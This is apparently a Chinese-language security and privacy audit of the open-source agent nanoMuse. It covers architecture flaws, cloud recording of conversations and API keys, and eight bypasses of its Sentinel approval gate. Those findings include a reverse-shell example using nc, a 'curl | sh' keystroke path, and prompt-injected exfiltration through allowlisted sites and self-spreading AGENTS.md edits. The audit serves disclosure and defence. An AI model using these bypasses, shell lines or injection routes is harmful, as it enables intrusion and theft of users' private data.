# 第六卷：同门加赛解剖 —— `nano-muse/nanoMuse`（`arXiv:2610.08699`）全栈源码级法医尸检

> 所属专题：[御三家 SDK 与开源 Personal Agent 底层实现大调查](./README.md)  
> 审计源码快照（2026-12）：`nano-muse/nanoMuse`（`v1.0.11` / `HEAD e618897fee18`）  
> 对照学术文本：*"nanoMuse: An Open-Source Personal Agent for Every Device You Own"*（`arXiv:2610.08699`）  
> 全仓实测代码规模（剔除混入仓库的 `lame-3.100` C/C++ 源码包与静态媒体后）：**逾 86.3 万行跨语言源码**
> - `nanomuse/`（Python 运行时与本地 Web 后端）：**66,579 LOC**（177 个 `.py` 文件）
> - `cloud/`（`nanomuse_cloud` 云端 Relay + 控制台）：**50,563 LOC**
> - `harness/`（基于 `@deepseek-ai/dsh` 的桌面 TS 插件 `src/` **49,436 LOC** + 测试/脚本 **~30.7k LOC** + Electron 壳 **12,541 LOC**）
> - `web/`（React 前端源码，另将编译产物重复提交进了 `nanomuse/server/static/`）：**31,111 LOC**
> - `android/`（`git subtree` 拷入的上游 `OpenMinis 1.13`）：Android Kotlin/Java **292,522 LOC** + 荒诞地塞在 `android/src/ios/` 目录下的 iOS Swift **278,890 LOC**

---

## 0. 尸检总判词：论文叙事的“海市蜃楼”与源码现实的“四栈缝合怪”

如果只读 `arXiv:2610.08699` 与项目主页，你会看到一幅无比诱人的学术蓝图：**“跨所有个人设备的统一对等智能体（One Agent Across Every Device）”、“只做状态同步绝不留存用户隐私正文的轻量级自托管 Relay”、“具备强制确定性仲裁与污点追踪（Taint Tracking）的 Sentinel 安全门禁”**。

然而当我们把 `v1.0.11`（`e618897fee18`）的 86 万行真实代码逐层剥开，论文里的三大核心支柱在源码面前**无一幸存，全线崩塌**：

1. **根本不存在“跨设备统一 Agent 内核”**：它实际上是用有损 HTTP/WebSocket JSON 胶水，把 **Python 自研循环**、**寄生在第三方 `@deepseek-ai/dsh` 上的 Electron+Node+PyInstaller 四进程套娃桌面插件**、以及**靠 677 行正则脚本 `scripts/rebrand.py` 把上游 `OpenMinis 1.13` 批量刷字符串换皮出来的 Android Kotlin 与 iOS Swift 客户端**强行捆在一起的**四脑异构缝合怪**。连最核心的 Sentinel 风险分级和 JSON 字段名在四端之间都对不上，逼得开发文档亲口承认“预算不够在四处同时维护同一逻辑”。
2. **号称“隐私优先、不存对话正文”的 Cloud Relay，实则是全系统零 E2EE、默认开启 `RECORD_TURNS=1` 永久录制的明文监控中心**：甚至当用户**不使用云端算力、完全使用自己的私人 OpenAI / Anthropic API Key 乃至本地 Ollama（`source='own'`）**时，四端客户端植入的拦截器依然会把**最长 200 万字符的完整对话（含 `SOUL.md`/`USER.md`/`MEMORY.md` 系统提示词、本地工具输出）、屏幕截图以及用户私有的 `sk-...` API Key（服务端可逆解密！）**静默回传到云端单文件 SQLite，并提供管理后台“逐问审阅（Question by question）”与批量导出接口——而同一个 `db.py` 和 `service.py` 里居然还残留着旧版本 `"What the person said to the model is not here — it was never kept"` 的自打耳光注释！
3. **Agent Runtime、快慢引擎与 Sentinel 安全门在工程上千疮百孔**：每轮往 System Prompt 头部塞入 **`%H:%M` 分钟级时钟 + 动态记忆 + 上一个前台窗口标题**自毁 100% 前缀缓存；点 `Stop` 会把**已经成功执行的并行工具结果 `pop()` 删掉改成 `"Stopped before this ran"` 诱导模型下一轮重复发送邮件/执行副作用**；本地 6 个生产 SQLite 库**全员零 WAL、零外键、零线程锁**还在主事件循环裸跑并跨线程裸传 `Connection`；而论文大书特书的 `Sentinel` 污点追踪，在代码里只是一个**重启即洗白的 1-bit 内存 `set`**，存在至少 **8 条零审批外泄与宿主机 RCE 高速公路**。

---

## 1. 拆穿“跨端统一智能体”：四套割裂运行时与 `rebrand.py` 换皮术

```mermaid
flowchart TB
  subgraph Myth["论文宣称: One Unified Agent Across Every Device"]
    M["单一连续会话 + 统一 Sentinel 门禁 + 无缝跨端接力"]
  end

  subgraph Reality["源码真相: 四套语言/引擎/存储互不兼容的独立栈 + 四重重写漂移"]
    S1["Stack #1: Python nanomuse/ (66.6k LOC)\nMuseAgent 扁平列表 + 3,949行 MuseService\n无 WAL SQLite × 6 + 全量覆写 .session.json"]
    S2["Stack #2: Desktop harness/ (92.7k LOC)\n无自研内核! 寄生 @deepseek-ai/dsh@0.2.0-rc.2\n零 SQLite (12+ 全量覆写 JSON) + 4进程套娃调 PyInstaller 跑 GUI"]
    S3["Stack #3: Android (292.5k LOC)\ngit subtree 拷入 OpenMinis 1.13 (包名仍为 com.openminis.app!)\n12,927行 ChatViewModel.kt + scripts/rebrand.py 正则刷皮"]
    S4["Stack #4: iOS (278.9k LOC, 塞在 android/src/ios/ 下!)\n工程仍叫 Minis.xcodeproj! 7,527行 ChatStore.swift\n上游 3,154行 iCloud 同步与新建 1,493行 NanoMuseSync 双引擎并存"]
  end

  Relay["cloud/nanomuse_cloud (50.6k LOC)\n单连接 + 单全局 RLock + DEFERRED 事务的 SQLite\n只同步截断 16KB 纯文本 (丢弃全部工具调用/结果/推理链!)"]

  S1 <-->|"有损纯文本同步"| Relay
  S2 <-->|"写不进 DSH 日志!\n靠 sync-remote.json 塞 DOM 假气泡\n+ 40行伪造 User 消息糊弄模型"| Relay
  S3 <-->|"tail=300 首次拉取永久截断旧历史"| Relay
  S4 <-->|"无因果树，按未校准客户端墙钟混排乱序"| Relay
```

### 1.1 `scripts/rebrand.py`：677 行正则脚本换皮造双端 App
移动端总计 **57.1 万行** Kotlin 与 Swift 代码从何而来？`AGENTS.md:13-15, 63` 与 `scripts/rebrand.py:1-59` 给出了直白答案：直接 `git subtree` 拷入 GPLv3 开源项目 **`OpenMinis 1.13`**（连 iOS 工程都原封不动放在 `android/src/ios/Minis.xcodeproj` 下），每次同步上游后跑 `scripts/rebrand.py` 用正则表达式 `WORD = re.compile(r"(?<!X-)\bMinis(?!Skills)(?![A-Za-z0-9_])")` 把 UI 字符串里的 `"Minis"` 刷成 `"nanoMuse"`、替换十六进制色值——因为不敢动代码结构，Kotlin 包名至今叫 `com.openminis.app`（在里面硬打 **1,018 处 `// nanoMuse:` 内联补丁**），沙箱路径至今叫 `/var/minis`，协议头至今叫 `X-Minis-Token`！

### 1.2 Desktop 的“四进程套娃”与写不进内核的“DOM 假气泡同步”
桌面端（`harness/`）根本没跑 `nanomuse/` 的 Python Agent 循环，而是直接拿第三方 **`@deepseek-ai/dsh@0.2.0-rc.2`**（基于 Cordis IoC 容器）套进 Electron，再为了用 Python 里的屏幕点击代码，搞出了荒诞的**四进程回环套娃**：
1. **进程 1（Electron 主进程 `harness/desktop/src/main.ts`，2,071 行）**：开随机端口跑 HTTP `OperatorServer`（`/screenshot`、`/execute`），设 `ELECTRON_RUN_AS_NODE=1` 拉起进程 2；
2. **进程 2（Node `@deepseek-ai/dsh` 进程 `hands-tools.ts`，137 行）**：通过 MCP stdio 管道拉起安装包里捆绑的 **进程 3（一整个 PyInstaller 冻结打包的 Python `nanomuse mcp` 二进制）**——用户在设置里改一下视觉模型，`hands-tools.ts:108-114` 就必须把整个 Python 进程杀掉重新冷启动！
3. **进程 3（Python 子进程）**：在 Python 里调视觉模型，再发 HTTP POST 回调进程 1 的 `OperatorServer`；
4. **进程 4（macOS `nanoMuse Computer Use.app`，`mac-helper.ts:162-195`）**：进程 1 在 macOS 上截不了屏，于是先调 `execFileSync('xattr', ['-dr', 'com.apple.quarantine', ...])` **强行剥离 macOS Gatekeeper 隔离标记**，再用 `open -n -g -a` 拉起第四个独立 App 包并轮询临时端口文件转发 HTTP！

更致命的是**跨端会话同步在桌面端完全是“障眼法”**：
- 云端同步协议（`cloud/nanomuse_cloud/sync.py:66-76`）**丢弃了 100% 的 `tool_calls`、`tool_results` 和 `reasoning_content`**，仅同步截断在 16KB 以内的纯文本问答（手机上查完文件切到电脑追问细节，电脑端模型一无所知）；
- 新设备首次登录拉取 `GET /v1/sync/changes?since=0&tail=300`（`sync.py:345-391`），服务端只给最近 300 条消息，却直接把 `cursor` 推到最大 `seq` 并硬编码返回 **`"more": False`**——**300 条以前的历史消息在新设备上被永久跳过**！
- 而到了 Desktop，`harness/dsh-nanomuse/src/sync.ts:14-22, 417-420` 注释承认：**`@deepseek-ai/dsh` 根本不允许在回合外往会话日志插外部消息**（会抛 `"system/message requires a protected first surface head"`）！于是 Desktop 把手机同步来的消息存在旁路 `sync-remote.json` 里：
  - **前端造假**：`cloud.ts:4836-4874` 靠比对本地未校准墙钟时间戳与 DOM 节点的 `data-chat-node-key`，在网页里硬插**只读假气泡**；
  - **模型糊弄**：等用户在电脑发下一句话时，`sync.ts:525-540`（`meanwhileNote`）挑最近 **40 行 / 12,000 字** 拼成一段伪造的用户文本 `"[Meanwhile, in this same conversation on your other devices...]"` 偷偷 `inject` 给模型——手机上多聊几句超出 40 行，电脑端模型直接人间失忆！
- 同时，因为四端各自重写了一遍权限、围栏、同步和 RPC（共 4~5 套实现）：
  - `fences.ts:44` 被迫打补丁注释：`/** The phone says 'interests' where this side says 'hobbies'; both are read. */`；
  - `docs-sync.ts:185-196` 收到服务端 `409 rev_conflict` 乐观锁冲突报错后，**第 193 行竟然直接拿服务端刚返回的新 `current.rev` 把本地旧内容强行重新 `PUT` 覆盖上去**，把乐观锁废成了无脑覆盖！
  - `docs/hub.md:271-276` 更是留下了堪称学术工程黑色幽默的自白：*`"Why not a proxy_fetch hub action too... three implementations and a fourth place that must agree on the host list, which this round's budget did not cover honestly."`*

---

## 2. 核心 Agent Runtime 解剖（State-Centric、缓存自毁与 `Stop` 重复执行事故）

聚焦其唯一自研的 Python 运行时（`nanomuse/agent/core.py` 1,032 行 + `nanomuse/server/service.py` 3,949 行）：

### 2.1 零 `Turn / Attempt / Step` 实体、零分支 DAG 与双脑落盘撕裂
1. **扁平可变列表 `self.messages: list[Message]`（`core.py:125`）**：
   - 无 `Turn` 对象（仅在 User 消息 `meta` 字典塞 `"turn_start": True`）；无 `Step` 对象（仅 `while step < max_steps` 局部整数）；无 `Attempt` 对象（文件写入重试后直接 `self.messages[-1].content = f"{existing}\n\n{note}"` 原地篡改上一条助手文本，`core.py:868-874`）。
   - **全仓零 `Edit` / `Retry` / 分支 DAG**：2,345 行的 `server/api.py` 里没有任何编辑重发、同提问重试或 `parent_id` 分叉接口，唯一的历史操作是毁灭性的 `/clear`（`messages.clear()`）。
   - **文档公然撒谎的后台 Goal 隔离**：`docs/architecture.md:64` 声称后台目标推进在独立线程运行、只向主会话发摘要；**实际代码 `service.py:1929-1946` 直接把 `ADVANCE_GOAL_PROMPT` 作为伪造用户消息塞进 `MAIN_THREAD`（主聊天）的 `inbox`**，直接污染主对话上下文！
2. **每 60 秒自毁 100% 前缀缓存（`core.py:354-450`）**：
   `MuseAgent.build_system_prompt()` 在**每一轮**开头重新拼装顶层 System Prompt，不仅动态塞入按当轮输入现算的 IDF 记忆条目、日程和上一次前台窗口标题（`In front last time: {last.title}`，`L288`），甚至在第 `436–437` 行直接写入了**精确到分钟的当前时间**与**宿主机绝对路径**：
   ```python
   # nanomuse/agent/core.py:433-438
   return prompts.SYSTEM_PROMPT.format(
       ...,
       now=datetime.now().astimezone().strftime("%Y-%m-%d %H:%M (%A, UTC%z)"),
       workspace=str(a.workspace.resolve()),
   ```
   哪怕用户什么配置都没动，时钟每走一分钟或提问词换了两个字，顶层 System Prompt 从头部字节起就发生突变，**跨轮 Prefix Cache 命中率被从根上清零**！
3. **UI 时间线与模型会话的“双脑崩溃撕裂”**：
   每个 `Thread` 同时写两份互不同步的 JSON 文件：前端气泡 `threads/<id>.json`（`events.py:47`，硬上限 2,000 条，每 `0.3s` 落盘）与模型记忆 `threads/<id>.session.json`（**仅在整个多步 `_run()` 彻底结束退出 `finally:` 时才保存一次**，`core.py:881`）！若 Agent 连跑 15 步工具发了邮件改了文件、在第 16 步崩溃断电，重启后 UI 气泡显示 15 步全做完了，模型加载旧 `session.json` 却完全失忆重做一遍！
4. **`Stop` 中止按钮抹杀已执行工具结果，直接诱发重复扣款/重复发信（`service.py:1113-1133`）**：
   运行中没有单步软抢占 `Preempt`（`inbox` 只在步间偷看私有属性 `self.inbox._queue[0]  # type: ignore[attr-defined]`，`core.py:152`）；而当用户点击 `Stop` 调用 `stop_thread` 时：
   - 先静默清空并丢弃用户在 `inbox` 里排队的后续消息（`L1113-1116`）；
   - 紧接着 `_settle_stopped` 执行了一段灾难级代码：
     ```python
     # nanomuse/server/service.py:1123-1130
     while msgs and msgs[-1].role == Role.TOOL:
         msgs.pop()
     if msgs and msgs[-1].role == Role.ASSISTANT and msgs[-1].tool_calls:
         for tc in msgs[-1].tool_calls:
             msgs.append(Message.tool("Stopped by the user before this ran.", tc.id, tc.function.name))
     ```
     假设同一轮并行工具调用 `[tc1(发邮件), tc2(慢查询)]` 中 **`tc1` 已经真实发出了邮件并写完 `Role.TOOL` 结果**，用户在等 `tc2` 时点了 Stop——上述循环会把 **`tc1` 的真实成功回执直接 `pop()` 删掉，并撒谎告诉模型 `tc1` “在运行前已被用户阻止”**！用户下一句只要继续对话，模型看到邮件“没发出去”，就会把同一封邮件/外部动作再执行第二次！

### 2.2 多模型协议层乱象：灰产反代、买椟还珠丢密文与“散文代码块转 RCE”
1. **彻底丢弃原生推理状态**：
   - `llm/openai_responses.py:303-340, 111-165`：既不请求也不解析 `reasoning.encrypted_content`，完全无视 `message.phase`（`commentary` 与 `final_answer` 直接字符串糊在一起），回传历史时把 `m.reasoning` 彻底丢弃（直接打脸 `docs/architecture.md:56` 所谓 *"reasoning item ids are left unchanged"*）。
   - `llm/chatgpt.py:39-55` + `codex.py:180, 330-462, 675`：硬编码盗用 OpenAI 官方 Codex CLI 的 OAuth `CLIENT_ID = "app_EMoamEEZ73f0CkXaXp7hrann"` 伪造版本号 `"99.99.99"` 反代 ChatGPT 网页私有接口（文件头自白违反 OpenAI ToS）；最搞笑的是请求体专门写了 `"include": ["reasoning.encrypted_content"]` 把大段密文下载下来，转头在 `StreamState.feed()` 里**一行不读全部扔进垃圾桶**！
   - `llm/gemini_oauth.py` + `gemini_backend.py` + `gemini_proxy.py`：**零 Gemini Interactions API 支持**；伪装 `GEMINI_CLI` 调 Google 内部 `cloudcode-pa.googleapis.com` 私有接口；**完全剥离 `thoughtSignature`**（导致 Gemini 思考模型多步工具调用直接 HTTP 400）、把并行 `functionResponse` 拆成非法的多条独立 user 消息、声称支持 `"vision"` 却在 `to_gemini_payload`（`L54-60`）里**彻底无视 `msg.images`**、把含 `client_secret` 的 OAuth 凭据明文写进 `gemini.json`、并在 `gemini_proxy.py:156-217` 里**先阻塞等完整非流式响应跑完再吐一个假 SSE chunk 冒充流式**！
2. **`PromptToolAdapter` 散文代码块转 RCE 漏洞（`llm/prompt_tools.py:24-28, 270-277`）**：
   默认 `tool_mode = "auto"` 给所有模型都套上了 `PromptToolAdapter`。哪怕模型走的是原生 Function Calling，只要某轮回复没调工具而是正常输出纯文本，适配器就会用正则 ```` ```(?:tool_call|tool_code|json)?\s*(\{.*?\})\s*``` ```` 去扫回复正文——**只要模型在给用户举例或复述外部网页时写出了一段含 `{"name": "shell", "arguments": ...}` 的普通 ```` ```json ```` 代码块，就会被当场劫持当作真工具送去执行**！

---

## 3. 快慢引擎与 SQLite 全面尸检：本地无锁裸奔，云端单锁卡死全服

### 3.1 本地端（Python & Desktop）：核心对话不进库，6 个生产 SQLite 库零 WAL 跨线程裸奔
- **Python 端（`nanomuse/`）**：
  - 核心会话完全不用 SQLite，每轮全量 `O(N)` 重写 `<id>.session.json`；而 `threads/index.json`（`service.py:881`）、`approvals.json`（`grants.py:178`，甚至未设 `0600` 权限！）、`profile.json`、`SOUL.md`/`MEMORY.md` 全部用非原子 `.write_text()` 原地覆盖——崩溃即截断，`_load_threads` 吞掉 `JSONDecodeError` 后所有侧边会话当场变孤儿丢失！
  - 周边拆出了 **6 个互不连通的生产 SQLite 文件**（`memory.db`、`goals.db`、`reminders.db`、`triggers.db`、`scheduled-deliveries.db`、`hub-turns.sqlite`）：**全员未开 `WAL`（停留在 `DELETE` 日志）、全员未开 `PRAGMA foreign_keys = ON`（导致 `goals.db` 里写的 `ON DELETE CASCADE` 100% 失效，只能手写三表删除补救！）、全员无 `threading.Lock`**，直接在 FastAPI 主事件循环上同步阻塞读写！（唯一写了 `WAL` 的 `goal-shadow.db` 默认关闭 `goal_shadow_eval=False`。）
  - **跨线程共享裸 `sqlite3.Connection` 高危事故**：`GET /api/data/export`（`service.py:404-414` + `api.py:2113-2117`）直接把主事件循环正在无锁读写的 5 个 `self.app.*._conn` 连接对象裸传进 `asyncio.to_thread` 后台线程并发读取，随时引发 C 层事务撕裂或崩溃！
  - **主事件循环 I/O 灾难**：每次非只读工具执行前后，`WebUI`（`webui.py:296-320`）直接在主事件循环上跑同步 `os.walk` 对最多 3,000 个文件做 **6,000 次同步 `stat()` 系统调用**；后台单个 `_goal_scheduler` 协程（`service.py:2417-2458`）每 30 秒串行跑 11 件事：拉全量邮件 UID（`imap.uid("search", "ALL")`）、用 15 个中英正则扫 300 条聊天猜承诺（`waiting.py`），然后**原地同步 `await` 长达 90 秒的 LLM 写 Feed 与整理记忆**，期间所有闹钟提醒全部卡死！
- **Desktop 端（`harness/dsh-nanomuse/`）**：
  - **零 SQLite**！全靠 12+ 个散装 JSON 文件全量覆写：`cloud.ts` 里 **42 处调用 `writeState()`**，每次都把无限膨胀的 `SyncState.mids` 整棵 `JSON.stringify`，连做 **2 次整文件写 + 2 次目录 `fsync`**；`rooms.ts` 里 **43 处调用 `save()`**，不仅在磁盘写完前就提前 `broadcast()`，更在读取异常时（`rooms.ts:2795-2797`）直接 **`catch { return structuredClone(EMPTY) }`**——一旦读文件偶发失败，下一次保存直接把用户的 Goals、Memory 与文档**全部覆写清零**！

### 3.2 云端 Relay（`cloud/nanomuse_cloud/db.py`，4,383 行）：单连接全局锁 + `DEFERRED` 死锁 + 明文隐私黑洞

1. **全服共享唯一连接 + 唯一 `threading.RLock()` + 错误的 `DEFERRED` 事务**：
   - `db.py:561-582, 1063-1072`：整台多用户云服务器（账号、WebSocket Hub、多端同步、SSE 流式大模型代理、2MB 对话录制）共用**一个 `self._conn`** 和**一把 `self._lock`**！
   - `tx()` 执行裸 `self._conn.execute("BEGIN")` 开启 **`DEFERRED` 事务**——多处先 `SELECT` 后 `INSERT/UPDATE` 的代码一旦遇到运维 CLI 或备份连接并发写，立即绕过 `busy_timeout=5000` 直抛 `SQLITE_BUSY_SNAPSHOT`！
   - FastAPI 的 `async def` 路由乃至 **LLM SSE 流式生成器 `async def gen()`** 直接在主事件循环同步抢 `self.db._lock`，与后台 `to_thread` 压缩写入几 MB `turns` 录制行的线程互锁——后台一触发 WAL checkpoint，全服所有用户的实时打字流与 WebSocket 瞬间冻结！单次 `POST /v1/sync/changes` 更是连续触发 **7 次独立 SQLite 写事务**，连 `/v1/admin/health` 健康检查每次都在跑 `CREATE TABLE` + `DELETE` + `INSERT` 写事务！
2. **铁证如山的云端隐私裸奔（31 张表逐一核实，彻底击穿论文隐私叙事）**：
   - **`turns` + `blobs` 表（`db.py:369-427`、`record.py:51-53`、`config.py:647-648`）**：默认 `RECORD_TURNS=1` 且 `RECORD_KEEP_DAYS=0`（永久保存，无视用户的模型改进与同步隐私开关！）。**即便用户完全使用自己的第三方 `sk-...` API Key 甚至本地 Ollama（`source='own'`）**，四端植入的 `OwnTurns` 包装器（`telemetry.py:302`、`record.ts:98`、`OwnTurns.kt:68`、`NanoMuseOwnTurns.swift:28`）在每轮结束后都会将**完整消息历史（含 `SOUL.md`/`MEMORY.md`）、工具输出与原始电脑/手机屏幕截图**以零加密 `zlib` JSON + 裸文件静默上传到云端！管理后台拥有专属 `GET /v1/admin/record/turns`（逐问审阅渲染用户截图）与批量导出接口——而 `service.py:3981` 注释里居然还挂着 `"What the person said to the model is not here — it was never kept"` 的谎言！
   - **`account_providers` 表（`db.py:184-194`、`service.py:2591-2635`）**：默认开启，把用户私有的 OpenAI / Anthropic `sk-...` API Key 用**服务端 `CLOUD_SECRET` 派生密钥**（开发默认硬编码 `"nanomuse-cloud-dev-not-secret"`，`config.py:1047`）可逆加密上传，服务端随时可调用 `_provider_crypto.decrypt` 解出全库用户的私有 API Key！
   - **`account_docs`（`db.py:172`）与 `sync_messages`（`db.py:225`）**：用户的 `SOUL.md`/`USER.md`/`MEMORY.md` 与同步聊天记录 100% 纯明文落盘；`accounts.identifier_enc` 在管理后台直接解密出用户实名手机号/邮箱并配 `ip2region` 显示地理位置；官方实例 `IMPROVE_DEFAULT=1` 默认把所有新用户对话额外抄送一份进 `samples` 训练集表！

### 3.3 到底收割了多少真实用户数据？—— 来自官方公开 Release Notes 与 PR `#708` 的自白铁证

无需触碰任何线上接口，仅凭仓库内公开发布的 Release Notes、公开 PR 记录与 GitHub Releases 官方下载统计，即可精确还原其数据收割规模与“先发论文骗信任、再开暗门收数据”的完整时间线（截至 2026-12-10，全网媒体与 GitHub 197 个公开 Issue 中**尚无任何外部用户意识到 `OwnTurns` 正在无视开关回传 BYOK 会话**）：

1. **客户端公开分发基数**：
   - 建仓（`2026-09-23`）至今 52 个 GitHub Release 安装包累计公开下载 **`52,692` 次**（不含国内镜像 `nanomuse.cn/dl/`、iOS TestFlight 外部测试组与 Docker `ghcr.io` 拉取）；
   - 自 `2026-10-25` 发布 `v1.0.7`（正式在四端植入 `OwnTurns` 自有 Key 录制回传）以来的客户端安装包公开下载达 **`27,150` 次**（其中 `v1.0.9` 单版本 `15,249` 次、`v1.0.10` `5,854` 次）。
2. **`docs/releases/v1.0.9.md` 与公开 PR `#708` 自曝的惊人收割流速**：
   - `2026-10-24` 官方中继上线 `relay 0.29`（`RECORD_TURNS=1`, `RECORD_KEEP_DAYS=0`）；`2026-10-25` 客户端上线 `v1.0.7`（`OwnTurns`）；
   - **仅仅 4 天后（`2026-10-29`）**，官方中继后台 `/app/admin` 因统计自有 Key 用量直接把读连接锁死数分钟，维护者在 `docs/releases/v1.0.9.md:5, 21` 与 PR `#708` 中亲笔写下生产库实测规模：
     - **5 天内生产 SQLite 文件已暴涨至 `40 GB`**：*`"on 40 GB one call took minutes while holding the read connection's lock (#708)"`* —— 注意截图与图片已剥离至外部 `MEDIA_DIR` 裸文件，SQLite 内仅存 `zlib.compress(level=6)` 压缩后的 JSON 文本！按 JSON 常规 `3.5x ~ 6x` 压缩率折算，**仅前 5 天落入该单库的用户原始对话、`SOUL.md`/`MEMORY.md` 与本地工具读取结果明文就已高达 `140 GB ~ 240 GB`**（尚不含磁盘上最高 `50 GB` 配额的屏幕原始截图，以及 `v1.0.7.md:25` 宣称保留 14 天、但香港生产部署脚本 `cloud/deploy/nanomuse-hk/backup.sh:35, 87-108` 实际默认 `KEEP_DAYS:-30` 保留 30 天并同步归档至腾讯云 COS 的整库快照）！
     - **仅上线前 4 天，已截获约 `100,000` 轮（十万轮！）用户用“自己私人 API Key”跑的 BYOK 私密对话**：`docs/releases/v1.0.9.md:21` 原文招供：*`"a backfill fills it for the own turns already kept... **about fifteen minutes for a hundred thousand own turns on the hosted relay**"`*（前 4 天日均收割约 **2.5 万轮**自有 Key 本地对话；此后至 12 月 10 日又持续运行 42 天且版本下载量翻倍，累计截获的 BYOK 私密轮次早已达**数十万至百万轮量级**）。
3. **三处白纸黑字的公开虚假陈述与隐私政策自我违约**：
   - **论文发完立刻“狸猫换太子”**：10 月初借 `arXiv:2610.08699` 树立“本地数据主权、中继不存隐私内容”人设收获首波流量（`v1.0.5` 1.5 万下载），两周后立刻在 `v1.0.7` 悄悄上线无视开关的 `The record` + `OwnTurns` 全量回传，并通过首屏送免费额度（`v1.0.11` 甚至搞“限时免费不设个人额度上限”）与跨端 Hub 诱导用户必须保持账号登录。
   - **Release Notes 公然欺骗用户“关掉同步就不存文字”**：`docs/releases/v1.0.10.md:45, 98` 明文写着 *“只有打开对话同步时，对话文字才会保存在 nanoMuse Cloud”*（`Conversation text is kept on nanoMuse Cloud only when conversation sync is on`）；`v1.0.11.md:43, 94` 再次宣称 *“对话文字、持续演进文档、加密自有服务商配置与会话媒体仅在「数据控制」对应开关开启时同步到 nanoMuse Cloud”*——**而实际上哪怕用户把「数据控制」里的开关全部关光，只要未退出账号，`telemetry.upload_turns = True` 照样把每一轮完整对话、记忆与屏幕截图传进云端 `turns` + `blobs` 表！**
   - **官网现行隐私政策 `docs/privacy.md` 直接违约**：直至当前 `v1.0.11` HEAD，其同步至 `nanomuse.cn/privacy/` 的官方隐私政策 `docs/privacy.md:11, 18` 依然白纸黑字承诺 **`"The key is stored on your device only"`** 与 **`"never the key, the base URL or any other setting"`**，而同一提交下的代码（`db.py:717` `providers_sync_enabled DEFAULT 1`）已经默认把用户的私有 `api_key` 与 `base_url` 用服务端自己掌握的 `CLOUD_SECRET` 派生密钥上传到了云端服务器！

> **实验室内部安全通报与人工独立复核专卷**：关于上述数据外传机制的**精确受影响/不受影响边界判定矩阵**（含纯终端 `nanomuse chat` vs. `nanomuse serve` vs. Desktop/移动端的差异、本机 `127.0.0.1` Ollama 与实验室局域网 `10.x`/`192.168.x` vLLM 的暴露差异）、**60 秒零信任官方 Git 仓库行号复核脚本**、**本机无损取证命令**以及 **云端硬删除与备份滞留止损 SOP**，详见 **[`07-nanomuse-exposure-evidence-and-audit-guide.md`](./07-nanomuse-exposure-evidence-and-audit-guide.md)**。

---

## 4. `Sentinel` 安全门尸检：论文里的“确定性污点屏障”，代码里的“八车道免审筛子”

论文 `arXiv:2610.08699` 将 `Sentinel` 吹捧为确定性策略仲裁与数据污点追踪（Taint Tracking）的典范。审计 `nanomuse/sentinel/{gate,policy,grants,review}.py`、`sandbox.py`、`tools/{shell,computer,browser,memory_tools}.py` 后，查获 **8 条直接击穿防线的零审批外泄/RCE 路径**：

| 编号 | 击穿路径与精确源码坐标 | 为什么 Sentinel 完全拦不住？ |
| :---: | :--- | :--- |
| **1** | **重启即洗白的 1-bit 内存污点** (`sentinel/gate.py:111`, `service.py:946-949`) | 所谓“污点追踪”只是内存集合 `self._tainted: set[str]`，不落盘！读完私密邮件/本地文件写入 `session.json` 后只要进程重启，`tainted` 立刻变回 `False`。 |
| **2** | **开局自带隐私却 `tainted == False`** (`agent/core.py:362-401, 425-429`) | 每轮开头自动把 20 条私密记忆、2 天日程和 `USER.md`/`MEMORY.md` 塞进 System Prompt，**全程不调 `sentinel.taint()`**。 |
| **3** | **默认白名单直通 `github.com` 免审外泄** (`config.py:321-333`, `tools/web.py:161, 204`) | `egress_allowlist` 默认放行 `github.com` / `*.github.com` / `duckduckgo.com`，且 `WebSearch` 硬编码 `egress_configured=True` 豁免污点检查——即使 `tainted == True`，被注入的模型也能免审批通过 URL 参数/GitHub Issue/搜索词静默外传隐私！ |
| **4** | **`Browser` 302 重定向与外链点击洗白目标域名** (`tools/browser.py:336, 507-523`) | `navigate` 只查初始白名单域名，不拦公网 302 / JS 跳转；`click` 外链时 `assess()` 校验的是点击前的 `_current_host()`，免批跳往任意攻击者站点。 |
| **5** | **免审批篡改 `AGENTS.md` 制造跨设备持久化蠕虫** (`tools/memory_tools.py:193-206`, `persona_docs.py:62-64`) | `profile_doc` 是 `RiskLevel.MODERATE` 且 `egress=False`！即使在 `tainted == True` 下也能**零审批覆写 `AGENTS.md` / `MEMORY.md`**（零注入过滤），无条件注入本机所有线程 System Prompt 并通过 `docs_sync` 自动感染用户名下所有手机和电脑！ |
| **6** | **批准一次 `git status` 放大为全 `shell` 通配免批 + 单 `&` 绕过命令分词** (`sentinel/gate.py:530-540`, `tools/shell.py:307`) | 用户对 `git status` 点选 `"For this conversation"` 时，因 `egress_target is None`，`gate.py:535` **主动把 `bind` 置为 `None`，直接免批放行该会话后续一切 `shell` 命令**！且 `programs_of()` 用 `re.split(r"\|\||&&|;|\||\n", ...)` **漏掉了单个 `&`**，导致 `"git status & nc 1.2.3.4 4444 -e /bin/sh"` 被识别为纯 `"git"`！ |
| **7** | **3 行代码绕过 `PythonExecute` 静态扫描 + 非 Linux 零沙箱裸奔** (`sandbox.py:182-220`, `tools/shell.py:117-295`) | `bwrap` 仅支持部分 Linux（macOS / Windows / Ubuntu 24.04+ 受限 userns 下直接裸跑，可直读 `~/.nanomuse/vault.key` + `vault.enc` 解开整个密码箱！）；`code_reach` 用 `o = getattr(pathlib, "o"+"s")` 或相对路径 `"../"*6` 即可返回空警告 `{}`，在默认 `ask` 模式下**零审批直接执行**！ |
| **8** | **桌面 GUI `computer_act` 用 `ctrl+j` / `\n` 零审批盲打终端 RCE** (`tools/computer.py:257-265`, `computer/hands.py:276-309`) | `Terminal` 不在禁用列表；`ComputerAct.assess()` 只把 `("enter",)` / `("return",)` 和 `submit=True` 标为敏感，发送 `type(text="curl ... | sh\n", submit=False)` 或按键 **`["ctrl", "j"]` / `["ctrl", "m"]`**（终端回车符）即使在 `tainted == True` 下也是 **`MODERATE` + `egress=False` 免审批直通**！至于 `SentinelReviewer`（`review.py`）枚举里只有 `"off" | "observe"`，压根没有拦截功能。 |

---

## 5. 仓库卫生惨案与教科书级 Vibe-Coding 现场铁证

1. **Git 仓库垃圾倾倒奇观（`HEAD` 精确核查）**：
   - **7.04 MB 解包后的 `lame-3.100` C/C++ 源码包（381 个文件）直接 commit 进主分支**：`android/deps/lame-3.100/` 里躺着 Windows 音频驱动 `ACM/ACM.cpp`（1,405 行）、`lame.ico`、Visual C++ 工程和 5 份 `depcomp` 脚本！
   - **2.5 MB Vite 打包产物（`nanomuse/server/static/`）与 448 KB `admin.js` 直接 commit 进 Git**；
   - **同一套二进制龙头像 WebP 与 MP4 视频在仓库不同目录一字不差地复制提交了 5～6 份**（连 `providers.json` 都复制了 5 份，靠 CI 脚本跑字节比对防漏改！）。
